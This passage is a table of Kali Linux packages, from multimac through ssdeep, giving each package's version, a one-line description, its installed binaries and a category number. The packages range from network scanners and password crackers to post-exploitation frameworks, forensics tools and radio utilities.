| multimac | 1.0.3-1kali4 | Create multiple MACs on an adapter | multimac | 16 |
| multimon-ng | 1.3.1+dfsg-1.1 | digital radio transmission decoder | multimon-ng | 18 |
| mxcheck | 2.0.1-0kali1 | Info and security scanner for e-mail servers | mxcheck | 4 |
| myrescue | 0.9.8-4 | rescue data from damaged disks | myrescue myrescue-bitmap2ppm myrescue-stat | 15 |
| naabu | 2.8.0-0kali2 | fast port scanner with a focus on reliability and simplicity | naabu | 3 |
| name-that-hash | 1.11.0-0kali1 | Identify MD5, SHA256 and 300+ other hash types | name-that-hash nth | 7 |
| nasm | 3.02-1 | General-purpose x86 assembler | nasm ndisasm | 12 |
| nasty | 0.6+git20220929.9830b7a-3+b1 | tool which helps you to recover your GPG passphrase | nasty | 7 |
| nbtscan | 1.7.2-3 | scan networks searching for NetBIOS information | nbtscan | 3 |
| nbtscan-unixwiz | 1.0.35-0kali4 | Scanner for open NETBIOS nameservers | nbtscan-unixwiz | 3 |
| ncat | 7.993+dfsg-1kali1 | NMAP netcat reimplementation | ncat | 6 |
| ncat-w32 | 5.59beta1-1kali3 | Netcat for the 21st century | ncat-w32 | 9 |
| ncrack | 0.7+debian-7 | High-speed network authentication cracking tool | ncrack | 7 |
| ncurses-hexedit | 0.9.7+orig-7.3 | Edit files/disks in hex, ASCII and EBCDIC | hexeditor | 12 |
| ndiff | 7.993+dfsg-1kali1 | The Network Mapper - result compare utility | ndiff | 3 |
| neo4j | 5.2.0+really4.4.26-0kali1 | Graph database Neo4j Community Edition | neo4j | 8 |
| netbase | 6.6 | Basic TCP/IP networking system | (library or data) | 25 |
| netcat-traditional | 1.10-51 | TCP/IP swiss army knife | nc.traditional | 6 |
| netdiscover | 0.21-1 | active/passive network address scanner using ARP requests | netdiscover | 3 |
| netexec | 1.5.1-0kali2 | Network Execution Tool | netexec nxc nxcdb | 4 |
| netmask | 2.5.0-1 | helps determine network masks | netmask | 3 |
| netscanner | 0.7.4-0kali1 | Network scanner & diagnostic tool with modern TUI | netscanner | 3 |
| netsed | 1.4-1 | network packet-altering stream editor | netsed | 16 |
| netsniff-ng | 0.6.9-2+b1 | Linux network packet sniffer toolkit | astraceroute bpfc curvetun flowtop ifpps mausezahn netsniff-ng trafgen | 16 |
| netwag | 5.39.0+dfsg-0.1 | graphical frontend for netwox | netwag | 16 |
| nextnet | 0.0.2-0kali2 | pivot point discovery tool in Go | nextnet | 3 |
| ngrep | 1.49.0+ds-1 | grep for network traffic | ngrep | 16 |
| nikto | 1:2.6.1-0kali1 | web server security scanner | nikto replay | 5 |
| nipper-ng | 0.11.10-1kali3 | Device security configuration review tool | nipper | 23 |
| nishang | 0.7.6+git20210724.414ee11-0kali1 | Collection of PowerShell scripts and payloads | nishang | 6 |
| nmap | 7.993+dfsg-1kali1 | The Network Mapper | nmap nping | 3 |
| nmapsi4 | 0.6~alpha1-1 | graphical interface to nmap, the network scanner | nmapsi4 | 3 |
| notus-scanner | 23.0.0-1 | vulnerable products detection (Python 3) | notus-scan-start notus-scanner notus-subscriber | 23 |
| ntpsec-ntpdate | 1.2.5+dfsg-1 | client for setting system time from NTP servers | ntpdate ntpdate-debian | 8 |
| nuclei | 3.11.1-0kali1 | Fast and customizable vulnerability scanner based on simple YAML based DSL | nuclei | 5 |
| oathtool | 2.6.15-1+b1 | OATH Toolkit oathtool command line tool | oathtool | 7 |
| obsidian | 1.7.7-0kali1 | Private and flexible writing app that adapts to the way you think | (library or data) | 25 |
| oclgausscrack | 1.3-1kali3 | Cracks verification hashes of the Gauss Virus | gausscombinator gaussfilter oclgausscrack | 7 |
| odat | 5.1.1-0kali4 | Oracle Database Attacking Tool | odat | 4 |
| offsec-awae-python2 | 2026.3.0 | Python 2 resources for OffSec's AWAE/WEB-300 | (library or data) | 13 |
| ohrwurm | 0.1-1kali4+b1 | RTP fuzzer | ohrwurm | 20 |
| oletools | 0.60.2-0kali1 | analyze MS OLE2 files and MS Office documents | ezhexviewer ftguess mraptor msodde olebrowse oledir olefile oleid olemap olemeta oleobj oletimes olevba pyxswf rtfobj | 15 |
| ollydbg | 1.10-1kali5 | 32-bit assembler level analysing debugger | ollydbg | 12 |
| onesixtyone | 0.3.4-1 | fast and simple SNMP scanner | onesixtyone | 4 |
| openocd | 0.12.0-4 | Open on-chip JTAG/SWD debug solution for embedded target devices | openocd | 19 |
| opentaxii | 0.9.3-0kali3 | TAXII server implementation from EclecticIQ | opentaxii-add-api-root opentaxii-add-collection opentaxii-create-account opentaxii-delete-blocks opentaxii-job-cleanup opentaxii-run-dev opentaxii-sync-data opentaxii-update-account | 23 |
| openvas-scanner | 23.51.0+ds-2+b1 | remote network security auditor - scanner | openvas openvas-nasl openvas-nasl-lint | 23 |
| openvpn | 2.7.10-1 | virtual private network daemon | openvpn | 25 |
| ophcrack | 3.8.0-4 | Microsoft Windows password cracker using rainbow tables (gui) | ophcrack | 7 |
| ophcrack-cli | 3.8.0-4 | Microsoft Windows password cracker using rainbow tables (cmdline) | ophcrack-cli | 7 |
| oscanner | 1.0.6-1kali4 | Oracle assessment framework | oscanner | 4 |
| ospd-openvas | 22.10.6-1 | OSP server implementation to allow GVM to remotely control an OpenVAS Scanner | ospd-openvas | 23 |
| osrframework | 0.20.5-0kali3 | Open Sources Research Framework | alias_generator alias_generator.py checkfy checkfy.py domainfy domainfy.py mailfy mailfy.py osrf osrframework-cli phonefy phonefy.py searchfy searchfy.py usufy usufy.py | 1 |
| owasp-mantra-ff | 0.9-1kali5 | Web application security testing framework built on top of Firefox | owasp-mantra-ff | 5 |
| owl | 0~git20220130-0kali1+b1 | open Apple Wireless Direct Link (AWDL) | owl | 17 |
| p0f | 3.09b-4 | Passive OS fingerprinting tool | p0f | 3 |
| pack | 0.0.4+git20191128.fd779b2-0kali3 | Password analysis and cracking kit | dictstat maskgen policygen rulegen statsgen | 7 |
| pack2 | 0.1.0~git20200929.da4b245-0kali4 | Password analysis and cracking kit 2 | pack2 | 7 |
| pacu | 1.7.0-0kali1 | Open Source AWS Exploitation Framework | pacu | 21 |
| padbuster | 0.3.3+git20210818.50e4a3e-1kali1 | Script for performing Padding Oracle attacks | padbuster | 5 |
| paramspider | 1.0.1-3 | Mining parameters from the dark corners of Web Archives | paramspider | 5 |
| paros | 3.2.13-1kali6 | Web application proxy | paros | 5 |
| parsero | 0.81~git20140929-0kali2 | Robots.txt audit tool | parsero | 5 |
| parted | 3.8-3 | disk partition manipulator | parted partprobe | 15 |
| pasco | 20040505-4 | Internet Explorer cache forensic analysis tool | pasco | 15 |
| passdetective | 1.1.0-0kali1 | CLI tool that scans shell command history | PassDetective | 7 |
| passing-the-hash | 0~2015.12.37+b1 | Patched tools to use password hashes as authentication input | pth-curl pth-net pth-rpcclient pth-smbclient pth-smbget pth-sqsh pth-winexe pth-wmic pth-wmis | 8 |
| patator | 1.1.0-1 | Multi-purpose brute-forcer | patator | 7 |
| patchleaks | 0.0~git20251113.3c53291-0kali1 | Go from a CVE number to the exact patched code and its vulnerability analysis | PatchLeaks patchleaks | 6 |
| payloadsallthethings | 2.1-0kali2 | Collection of useful payloads and bypasses | payloadsallthethings | 6 |
| pdf-parser | 0.7.14-0kali1 | Parses PDF files to identify fundamental elements | pdf-parser | 15 |
| pdfcrack | 0.21-1 | PDF files password cracker | pdfcrack | 7 |
| pdfid | 0.2.10-0kali1 | Scans PDF files for certain PDF keywords | pdfid | 15 |
| peass | 20261222.9951953f-0kali1 | Privilege Escalation Awesome Scripts SUITE | linpeas peass winpeas | 9 |
| peirates | 1.1.28-0kali1 | Kubernetes Penetration Testing tool | peirates | 21 |
| penelope | 0.21.0-1 | advanced shell handler for penetration testing and CTFs | penelope | 6 |
| perl-cisco-copyconfig | 1.4-1kali3 | Provides methods for manipulating Cisco devices | (library or data) | 3 |
| phishery | 1.0.2-0kali2 | Basic Auth Credential Harvester with Word Doc Template Injector | phishery | 22 |
| photon | 1.3.0-0kali2 | Incredibly fast crawler designed for open source intelligence | photon | 5 |
| photorec | 7.2-2+b2 | file recovery tool | fidentify photorec | 15 |
| php | 2:8.6+107.really.8.4 | server-side, HTML-embedded scripting language (default) | (library or data) | 5 |
| php-mysql | 2:8.6+107.really.8.4 | MySQL module for PHP [default] | (library or data) | 5 |
| phpggc | 0.20230428-0kali1 | Generate payloads that exploit unsafe object deserialization | phpggc | 5 |
| phpsploit | 3.2+git20240329.aea961d-0kali1 | Stealth post-exploitation framework | phpsploit | 6 |
| pipal | 3.4.0-0kali1 | Statistical analysis on password dumps | pipal | 7 |
| pipx | 1.22.0-1 | execute binaries from Python packages in isolated environments | pipx | 25 |
| pixiewps | 1.4.2-5 | Offline WPS bruteforce tool | pixiewps | 17 |
| plaso | 20260119-2kali1 | super timeline all the things -- metapackage | (library or data) | 15 |
| plocate | 1.1.25-4 | much faster locate | plocate plocate-build updatedb.plocate | 25 |
| pnscan | 1.14.1-2 | Multi threaded port scanner | pnscan t_listen | 3 |
| pocsuite3 | 2.1.0-2 | Open-sourced remote vulnerability testing framework | poc-console pocsuite | 6 |
| polenum | 1.7-1 | Extracts the password policy from a Windows system | polenum | 4 |
| pompem | 0.2.0-8 | Exploit and Vulnerability Finder | pompem | 6 |
| portspoof | 2.0-0kali1 | enhance OS security through a set of techniques | portspoof portspoof-start portspoof-stop | 16 |
| poshc2 | 9.0-0kali1 | proxy aware C2 framework | _posh-common fpc posh posh-api-server posh-config posh-cookie-decrypter posh-log posh-project posh-server posh-service posh-stop-service | 11 |
| powercat | 0.0~git20240305.4e33fdf-0kali1 | netcat features all in powershell v2 | powercat | 6 |
| powershell | 7.6.11-1.deb | PowerShell is an automation and configuration management platform. | pwsh | 8 |
| powershell-empire | 7.1.0-0kali1 | PowerShell and Python post-exploitation agent | powershell-empire starkiller starkiller-start starkiller-stop | 11 |
| powersploit | 3.0.0+git20200817.d943001-0kali1 | PowerShell Post-Exploitation Framework | powersploit | 6 |
| princeprocessor | 0.22-6 | standalone password candidate generator using the PRINCE algorithm | princeprocessor | 7 |
| protos-sip | 1.0-1kali6 | SIP test suite | protos-sip | 20 |
| proxify | 0.0.5-0kali3 | Swiss Army knife Proxy tool for HTTP/HTTPS traffic capture, manipulation | mitmrelay proxify replay-proxify | 5 |
| proximoth | 1.0.0-0kali1 | Control Frame Attack Vulnerability Detection Tool | proximoth | 17 |
| proxmark3 | 4.21611-0kali1 | Firmware, flasher, and client for the Proxmark3 | proxmark3 | 18 |
| proxmark3-common | 4.21611-0kali1 | scripts for the Proxmark3 | pm3 pm3-flash pm3-flash-all pm3-flash-bootrom pm3-flash-fullimage | 18 |
| proxychains4 | 4.18-1 | redirect connections through socks/http proxies (proxychains-ng) | proxychains4 proxychains4-daemon | 10 |
| proxytunnel | 1.13.0-2 | Help SSH and other protocols through HTTP(S) proxies | proxytunnel | 10 |
| pskracker | 0.3.1+git20230831-1kali3 | collection of WPA/WPA2/WPS default keys generators/pingens | pskracker | 17 |
| pspy | 1.2.1-0kali1 | Monitor Linux processes without root permissions | pspy pspy-binaries | 9 |
| pst-utils | 0.6.76-1.3+b1 | tools for reading Microsoft Outlook PST files | lspst nick2ldif pst2dii pst2ldif readpst | 15 |
| ptunnel | 0.72-5 | Tunnel TCP connections over ICMP packets | ptunnel | 10 |
| ptunnel-ng | 1.43-4 | Tunnel TCP connections over ICMP packets | ptunnel-ng | 10 |
| putty-tools | 0.85-3 | command-line tools for SSH, SCP, and SFTP | plink pscp psftp psusan puttygen | 10 |
| pwnat | 0.3.0-0kali2 | NAT to NAT client-server communication | pwnat | 10 |
| pwncat | 0.1.2-0kali3 | netcat on steroids | pwncat | 6 |
| pyinstaller | 6.22.2+ds-3 | Utility to bundle a Python application into a single package | pyi-archive_viewer pyi-bindepend pyi-grab_version pyi-makespec pyi-set_version pyinstaller | 12 |
| pyinstxtractor | 2026.07-0kali1 | PyInstalller Extractor | pyinstxtractor | 12 |
| python2 | 2.7.18-3 | interactive high-level object-oriented language (Python2 version) | pdb2 pydoc2 pygettext2 | 13 |
| python3-atomic-operator | 0.9.1-0kali2 | module to execute Atomic Red Team tests (Python 3) | atomic-operator | 11 |
| python3-capstone | 5.0.9-1 | lightweight multi-architecture disassembly framework - Python bindings | (library or data) | 12 |
| python3-ciphey | 5.14.0-0kali3 | automated decryption/decoding/cracking tool (Python 3) | ciphey | 14 |
| python3-dfdatetime | 20260730-1 | Digital Forensics date and time library for Python 3 | (library or data) | 15 |
| python3-dfvfs | 20251019-1kali3 | Digital Forensics Virtual File System | (library or data) | 15 |
| python3-dfwinreg | 20260411-1 | Digital Forensics Windows Registry library for Python 3 | (library or data) | 15 |
| python3-distorm3 | 3.5.2b+ds-1 | powerful disassembler library for x86/AMD64 binary streams (Python3 bindings) | (library or data) | 12 |
| python3-dploot | 3.1.2-0kali1 | Python rewrite of SharpDPAPI | dploot | 8 |
| python3-gmpy2 | 2.2.1-6 | interfaces GMP to Python 3 for fast, unbound-precision computations | (library or data) | 14 |
| python3-impacket | 0.13.1-1 | Python3 module to easily build and dissect network protocols | impacket-netview impacket-rpcdump impacket-samrdump impacket-secretsdump impacket-wmiexec | 8 |
| python3-ldapdomaindump | 0.9.4-2 | Active Directory information dumper via LDAP (Python 3) | ldapdomaindump ldd2bloodhound ldd2pretty | 8 |
| python3-pip | 26.3.1+dfsg-1 | Python package installer | pip pip3 | 25 |
| python3-plaso | 20260119-2kali1 | super timeline all the things -- Python 3 | plaso-image_export plaso-log2timeline plaso-pinfo plaso-psort plaso-psteal | 15 |
| python3-pyinstaller | 6.22.2+ds-3 | Python modules to bundle a Python application into a single package | (library or data) | 12 |
| python3-requests | 2.34.2-2 | elegant and simple HTTP library for Python3, built for human beings | (library or data) | 25 |
| python3-sage | 10.10-4 | Open Source Mathematical Software - Python 3 library | (library or data) | 14 |
| python3-scapy | 2.8.0+dfsg-1 | Packet generator/sniffer and network scanner/discovery (Python 3) | scapy scapy3 | 16 |
| python3-virtualenv | 21.19.0+ds-1 | Python virtual environment creator | virtualenv | 25 |
| python3-wsgidav | 4.4.1-0kali1 | generic and extendable WebDAV server (Python 3) | wsgidav | 10 |
| qemu-system-x86 | 1:11.1.4+ds-1 | QEMU full system emulation binaries (x86) | kvm qemu-system-amd64 qemu-system-i386 qemu-system-x86_64 qemu-system-x86_64-microvm | 13 |
| qemu-user | 1:11.1.4+ds-1 | QEMU user mode emulation (static binaries) | qemu-aarch64 qemu-aarch64_be qemu-alpha qemu-amd64 qemu-arm qemu-arm64 qemu-armeb qemu-armel qemu-armhf qemu-hexagon qemu-hppa qemu-i386 qemu-loong64 qemu-loongarch64 qemu-m68k qemu-microblaze qemu-microblazeel qemu-mips qemu-mips64 qemu-mips64el qemu-mipsel qemu-mipsn32 qemu-mipsn32el qemu-or1k qemu-powerpc qemu-ppc qemu-ppc64 qemu-ppc64el qemu-ppc64le qemu-riscv32 qemu-riscv64 qemu-s390x qemu-sh4 qemu-sh4eb qemu-sparc qemu-sparc32plus qemu-sparc64 qemu-x86_64 qemu-xtensa qemu-xtensaeb | 13 |
| qsreplace | 0.0.3-0kali1 | Accept URLs on stdin, replace all query string values with a user-supplied value | qsreplace | 5 |
| qsslcaudit | 0.8.3-0kali2 | test SSL/TLS clients how secure they are | qsslcaudit | 4 |
| quark-engine | 26.5.1-0kali2 | Android Malware (Analysis \| Scoring System) | freshquark quark | 12 |
| radare2 | 6.0.4+dfsg-1 | free and advanced command line hexadecimal editor | r2 r2agent r2pm r2r r2sdb rabin2 radare2 radiff2 rafind2 ragg2 rahash2 rapatch2 rarun2 rasign2 rasm2 ravc2 rax2 | 12 |
| rainbowcrack | 1.8-0kali3 | Rainbow table password cracker | rcrack rt2rtc rtc2rt rtgen rtmerge rtsort | 7 |
| rake | 13.4.2-1 | ruby make-like utility | rake | 25 |
| rarcrack | 0.2+20240214~413ea3a-2 | Password cracker for rar archives | rarcrack | 7 |
| raven | 1.1.0-1 | Python tool that extends the capabilities of the http.server Python module | raven | 10 |
| rcracki-mt | 0.7.0-1kali5 | Version of rcrack that supports hybrid and indexed tables | rcracki_mt | 7 |
| rdate | 1:1.11-3 | sets the system's date from a remote host with network time protocol | rdate | 25 |
| rdesktop | 1.9.1-1 | RDP client for Windows NT/2000 Terminal Server and Windows Servers | rdesktop rdesktop-rdpear-helper | 4 |
| readpe | 0.85.1-1+b2 | command-line tools to manipulate Windows PE files | ofs2rva pedis pehash peldd pepack peres pescan pesec pestr readpe rva2ofs | 12 |
| reaver | 1.6.6-2+b1 | brute force attack tool against Wi-Fi Protected Setup PIN number | reaver wash | 17 |
| rebind | 0.3.4-1kali10 | DNS rebinding tool | dns-rebind | 5 |
| recon-ng | 5.1.2-2 | Web Reconnaissance framework written in Python | recon-cli recon-ng recon-web | 1 |
| reconspider | 1.0.7-0kali2 | OSINT Framework for scanning IP Address, Emails, Websites, Organizations | reconspider | 1 |
| recordmydesktop | 0.4.0-2 | Captures audio-video data of a Linux desktop session | recordmydesktop | 25 |
| recoverdm | 0.20-9 | recover files on disks with damaged sectors | mergebad recoverdm | 15 |
| recoverjpeg | 2.6.3-7 | recover JFIF (JPEG) pictures and MOV movies | recoverjpeg recovermov remove-duplicates sort-pictures | 15 |
| redfang | 2.5-1kali5 | Locates non-discoverable bluetooth devices | fang | 18 |
| redsnarf | 0~git20170822-0kali6 | Pentesting tool for retrieving credentials from Windows workstations | redsnarf | 8 |
| redsocks | 0.5-2+b5 | arbitrary TCP connection redirector to a SOCKS or HTTPS proxy server | redsocks | 10 |
| reglookup | 1.0.1+svn296-3 | utility to analysis for Windows NT-based registry | reglookup reglookup-recover reglookup-timeline | 15 |
| regripper | 3.0~git20260527.ec96dd4+dfsg-1 | perform forensic analysis of registry hives | regripper | 15 |
| rekono | 2.0.1-0kali1 | offensive security platform that automates attack surface discovery | rekono | 23 |
| rephrase | 0.2-4 | Specialized passphrase recovery tool for GnuPG | rephrase | 7 |
| responder | 3.2.2.0-0kali2 | LLMNR/NBT-NS/mDNS Poisoner | responder responder-BrowserListener responder-DHCP_Auto responder-FindSQLSrv responder-Icmp-Redirect responder-MultiRelay responder-RunFinger | 8 |
| restic | 0.20.0-1 | backup program with multiple revisions, encryption and more | restic | 25 |
| rev-proxy-grapher | 0~git20180301-0kali2 | Reverse proxy grapher | rev-proxy-grapher | 5 |
| rfcat | 1:3.0.0-0kali1 | Swiss army knife of sub-GHz radio | rfcat rfcat_bootloader rfcat_msfrelay rfcat_server | 18 |
| rfdump | 1.6-9.1+b1 | tool to decode RFID tag data | rfdump | 18 |
| rfkill | 2.42.4-1 | tool for enabling and disabling wireless devices | rfkill | 16 |
| ridenum | 1.7-0kali4 | Null session RID cycle attack tool | ridenum | 4 |
| rifiuti | 20040505-4 | MS Windows recycle bin analysis tool | rifiuti | 15 |
| rifiuti2 | 0.8.2-1 | replacement for rifiuti, a MS Windows recycle bin analysis tool | rifiuti-vista rifiuti2 | 15 |
| rizin | 0.9.1-0kali1 | reverse engineering framework and command-line toolset | rizin rz-ar rz-asm rz-ax rz-bin rz-diff rz-find rz-gg rz-hash rz-run rz-sign rz-test | 12 |
| rizin-cutter | 2.5.0-0kali1+b1 | reverse engineering platform powered by rizin | cutter | 12 |
| rkhunter | 1.4.6-14 | rootkit, backdoor, sniffer and exploit scanner | rkhunter | 15 |
| rling | 1.89-0kali1 | better rli | dedupe getpass rehex rling splitlen | 7 |
| robotstxt | 1.1.1-0kali2 | robots.txt exclusion protocol implementation for Go language | robots.txt-check | 5 |
| ropper | 1.13.13-0kali1 | rop gadget finder and binary information tool | ropper | 13 |
| routerkeygenpc | 1.1.0+git20190721.c1f1665-0kali2+b2 | Router Keygen generate default WPA/WEP keys | routerkeygen routerkeygen-cli | 17 |
| routersploit | 3.4.7-0kali3 | Exploitation Framework for Embedded Devices | routersploit rsf.py | 6 |
| rsakeyfind | 1:1.0-8 | locates BER-encoded RSA private keys in memory images | rsakeyfind | 14 |
| rsmangler | 1.5-0kali3 | Wordlist mangling tool | rsmangler | 7 |
| rtl-sdr | 2.0.3-1 | Software defined radio receiver for Realtek RTL2832U (tools) | rtl_adsb rtl_biast rtl_eeprom rtl_fm rtl_power rtl_sdr rtl_tcp rtl_test | 18 |
| rtpbreak | 1.3a-1kali5 | Detects, reconstructs, and analyzes RTP sessions | rtpbreak | 20 |
| rtpflood | 1.0-1kali3 | Tool to flood any RTP device | rtpflood | 20 |
| rtpinsertsound | 3.0-1kali4+b1 | Inserts audio into a specified stream | rtpinsertsound | 20 |
| rtpmixsound | 3.0-1kali5+b1 | Mixes pre-recorded audio in real-time | rtpmixsound | 20 |
| rubeus | 1.6.4-0kali1 | Raw Kerberos interaction and abuses | rubeus | 8 |
| ruby-pedump | 0.6.5-0kali1 | dump win32 PE executable files with a pure ruby | pedump-ruby | 12 |
| rustscan | 2.4.1-1 | Faster Nmap Scanning with Rust | rustscan | 3 |
| rz-ghidra | 0.9.0-0kali1 | ghidra decompiler and sleigh disassembler for rizin | (library or data) | 12 |
| s3scanner | 3.0.0-0kali2 | tool to find open S3 buckets and dump their contents | s3scanner | 21 |
| safecopy | 1.7-8 | data recovery tool for problematic or damaged media | safecopy | 15 |
| sagemath | 10.10-4 | Open Source Mathematical Software | sage | 14 |
| sakis3g | 0.2.0e+git20150717-0kali2 | Tool for establishing 3G connections | sakis3g | 17 |
| samba | 2:4.25.4+dfsg-1 | SMB/CIFS file, print, and login server for Unix | eventlogadm mvxattr nmbd oLschema2ldif pdbedit profiles sharesec smbd smbstatus | 4 |
| samba-common-bin | 2:4.25.4+dfsg-1 | Samba common files used by both the server and the client | dbwrap_tool net nmblookup samba-log-parser samba-regedit smbcontrol smbpasswd testparm winexe | 4 |
| samdump2 | 3.0.0-8 | Dump Windows 2k/NT/XP password hashes | samdump2 | 7 |
| sara | 1.5.0-0kali1 | RouterOS Security Inspector | sara | 3 |
| sasquatch | 4.5.1-0kali2 | Tool to extract vendor specific SquashFS images | sasquatch sasquatch-v4be | 15 |
| sbd | 1.37-1kali6 | Secure backdoor for Linux and Windows | sbd | 6 |
| scalpel | 1.60+git20240110.6960eb2-2 | fast filesystem-independent file recovery | scalpel | 15 |
| scrappy | 0.2.0-0kali1 | Generate targeted wordlists from PDF documents | scrappy | 7 |
| screen | 5.0.2-1 | terminal multiplexer with VT100/ANSI terminal emulation | screen | 19 |
| scrounge-ntfs | 0.9-11 | Data recovery program for NTFS filesystems | scrounge-ntfs | 15 |
| sctpscan | 0.1-1kali5+b1 | SCTP network scanner for discovery and security | sctpscan | 3 |
| sdrangel | 8.2.0+dfsg-1 | Qt-based SDR front-end for various devices | sdrangel sdrangel-mcp-bridge sdrangelbench sdrangelsrv | 18 |
| seclists | 2026.2-0kali1 | Collection of multiple types of security lists | seclists | 7 |
| secure-socket-funneling-windows-binaries | 3.0.0-0kali5 | SSF - windows binaries | (library or data) | 10 |
| sendemail | 1.56-5.3 | lightweight, command line SMTP email client | sendEmail sendemail | 4 |
| sentrypeer | 4.0.4-0kali3 | SIP peer to peer honeypot for VoIP | sentrypeer | 16 |
| set | 8.1.3+git20260604-0kali1 | Social-Engineer Toolkit | se-toolkit setoolkit | 22 |
| sfuzz | 0.7.0-1kali4 | Black Box testing utilities | sfo sfuzz | 13 |
| sharphound | 2.18.0-0kali1 | C# Data Collector for BloodHound | sharphound | 8 |
| sharpshooter | 2.0+git20240315.f3235c5-0kali2 | Payload Generation Framework | sharpshooter | 6 |
| shed | 1.16-2 | simple hex editor with a pico-style interface | shed | 12 |
| shell-gpt | 1.5.1-0kali1 | Command-line productivity tool powered by AI large language models | sgpt | 25 |
| shellfire | 0.16-0kali2 | exploiting LFI, RFI, and command injection vulnerabilities | shellfire | 5 |
| shellnoob | 2.1+git20170425-0kali5 | Shellcode writing toolkit | shellnoob | 6 |
| shellter | 7.2-0kali3 | Dynamic shellcode injection tool and dynamic PE infector | shellter | 6 |
| sherlock | 0.16.0-3 | Find usernames across social networks | sherlock | 1 |
| sickle-pdk | 4.1.1-0kali2 | Payload development kit | sickle-pdk | 6 |
| sidguesser | 1.0.5-1kali4 | Guesses sids against an Oracle database | sidguess | 4 |
| siege | 4.1.7-1 | HTTP regression testing and benchmarking utility | bombardment siege siege.config siege2csv | 5 |
| sigma-cli | 4.2.0-0kali1 | Sigma command line interface | sigma-cli | 15 |
| silenttrinity | 0.4.6dev~20211029-0kali1 | asynchronous, collaborative post-exploitation agent | silenttrinity | 11 |
| siparmyknife | 11232011-1kali3 | SIP fuzzing tool | siparmyknife | 20 |
| sipcrack | 0.2-4+b2 | SIP login dumper/cracker | sipcrack sipdump | 20 |
| sipp | 3.3-1kali6 | Traffic generator for the SIP protocol | sipp | 20 |
| sippts | 4.2.2-0kali1 | Set of tools to audit SIP based VoIP Systems | sippts sippts-gui | 20 |
| sipsak | 0.9.8.1-1.1 | SIP Swiss army knife | sipsak | 20 |
| sipvicious | 0.3.8-1 | tools to audit SIP based VoIP systems | svcrack svcrash svmap svreport svwar | 20 |
| skipfish | 2.10b-2kali8 | fully automated, active web application security reconnaissance tool | skipfish | 5 |
| sleuthkit | 4.15.0+dfsg-0kali1 | tools for forensics analysis on volume and filesystem data | blkcalc blkcat blkls blkstat fcat ffind fiwalk fls fsstat hfind icat ifind ils img_cat img_stat istat jcat jls jpeg_extract mactime mmcat mmls mmstat pstat sigfind sorter srch_strings tsk_comparedir tsk_gettimes tsk_imageinfo tsk_loaddb tsk_recover usnjls | 15 |
| slimtoolkit | 1.40.11-0kali1 | optimization of your containers | slim-sensor slimtoolkit | 21 |
| sliver | 1.7.9-0kali1 | Implant framework | sliver-client sliver-server | 11 |
| slowhttptest | 1.9.0-1+b1 | application layer Denial of Service attacks simulation tool | slowhttptest | 24 |
| smbclient | 2:4.25.4+dfsg-1 | command-line SMB/CIFS clients for Unix | cifsdd mdsearch rpcclient smbcacls smbclient smbcquotas smbget smbspool smbtar smbtree | 4 |
| smbmap | 1.10.7-1 | handy SMB enumeration tool | smbmap | 4 |
| smtp-user-enum | 1.2-1kali4 | Username guessing tool for the SMTP service | smtp-user-enum | 4 |
| sn0int | 0.26.1-0kali1+b1 | Semi-automatic OSINT framework and package manager | sn0int | 1 |
| snaffler-ng | 1.7.0-0kali1 | SMB share credential and sensitive data scanner | snaffler | 4 |
| sniffjoke | 0.4.1-1kali2 | Transparent TCP connection scrambler | sj-commit-results sj-iptcpopt-probe sniffjoke sniffjoke-autotest sniffjokectl | 16 |
| snmp | 5.9.5.2+dfsg-5 | SNMP (Simple Network Management Protocol) applications | agentxtrap encode_keychange fixproc snmp-bridge-mib snmpbulkget snmpbulkwalk snmpcheck snmpconf snmpdelta snmpdf snmpget snmpgetnext snmpinform snmpnetstat snmpping snmpps snmpset snmpstatus snmptable snmptest snmptls snmptranslate snmptrap snmpusm snmpvacm snmpwalk | 4 |
| snmpcheck | 1.9-0kali2 | SNMP service enumeration tool | snmp-check | 4 |
| snmpd | 5.9.5.2+dfsg-5 | SNMP (Simple Network Management Protocol) agents | net-snmp-create-v3-user snmpd | 25 |
| snmpenum | 0-0kali5 | SNMP tabledump | snmpenum | 4 |
| snort | 3.13.3.0-kali1 | flexible Network Intrusion Detection System | appid_detector_builder.sh show_flows snort snort2lua u2boat u2spewfoo | 16 |
| snowdrop | 0.02b-18 | plain text watermarking and watermark recovery | sd-c sd-eng sd-engf | 14 |
| soapysdr-tools | 0.8.1-7+b2 | software defined radio interface library tools | SoapySDRUtil | 18 |
| socat | 1.8.1.3-2 | multipurpose relay for bidirectional data transfer | filan procan socat socat-broker.sh socat-chain.sh socat-mux.sh socat1 | 6 |
| sparrow-wifi | 2.0-0kali1 | Graphical Wi-Fi Analyzer for Linux | sparrow-wifi sparrowwifiagent | 17 |
| spiderfoot | 4.0-0kali5 | OSINT collection and reconnaissance tool | spiderfoot spiderfoot-cli | 1 |
| spike | 2.9-1kali11 | Network protocol fuzzer | citrix closed_source_web_server_fuzz dceoversmb dltest do_post generic_chunked generic_listen_tcp generic_send_tcp generic_send_udp generic_web_server_fuzz generic_web_server_fuzz2 gopherd halflife line_send_tcp msrpcfuzz msrpcfuzz_udp ntlm2 ntlm_brute pmspike post_fuzz post_spike quake quakeserver sendmsrpc ss_spike statd_spike sunrpcfuzz webfuzz x11_spike | 13 |
| spire | 1.15.0-0kali1 | toolchain of APIs for establishing trust between software systems | spire-agent spire-server | 21 |
| sploitscan | 0.14.3-3 | Search for CVE information | sploitscan | 6 |
| spooftooph | 0.5.2-1kali4 | Automates spoofing or cloning Bluetooth devices | spooftooph | 18 |
| spray | 2.1+git20190226-0kali3 | Password Spraying tool for Active Directory Credentials | spray | 8 |
| sprayhound | 0.0~git20260614.4a31205-0kali2 | Password spraying tool and Bloodhound integration | sprayhound | 8 |
| sprayingtoolkit | 0.0~git20201009.68f295d-0kali1 | Scripts to make password spraying attacks against Lync/S4B, OWA & O365 | atomizer spindrift sprayingtoolkit | 8 |
| spraykatz | 0.9.9-0kali2 | tool able to retrieve credentials on Windows machines | spraykatz | 8 |
| sqldict | 2.1-1kali6 | Dictionary attack tool for SQL Server | sqldict | 4 |
| sqlitebrowser | 3.13.1-1 | GUI editor for SQLite databases | sqlitebrowser | 4 |
| sqlmap | 1.10.12-1 | automatic SQL injection tool | sqlmap sqlmapapi | 5 |
| sqlmc | 1.1.0-0kali2 | Check all urls of a domain for SQL injections | sqlmc | 5 |
| sqlninja | 0.2.6-r1-1kali3 | SQL server injection and takeover tool | sqlninja | 5 |
| sqlsus | 0.7.2-1kali3 | MySQL injection tool | sqlsus | 5 |
| sqsh | 2.5.16.1-3+kali1 | commandline SQL client for MS SQL and Sybase servers | sqsh | 4 |
| ssdeep | 2.14.1+git20180629.57fcfff-4 | recursive piecewise hashing tool | ssdeep | 15 |
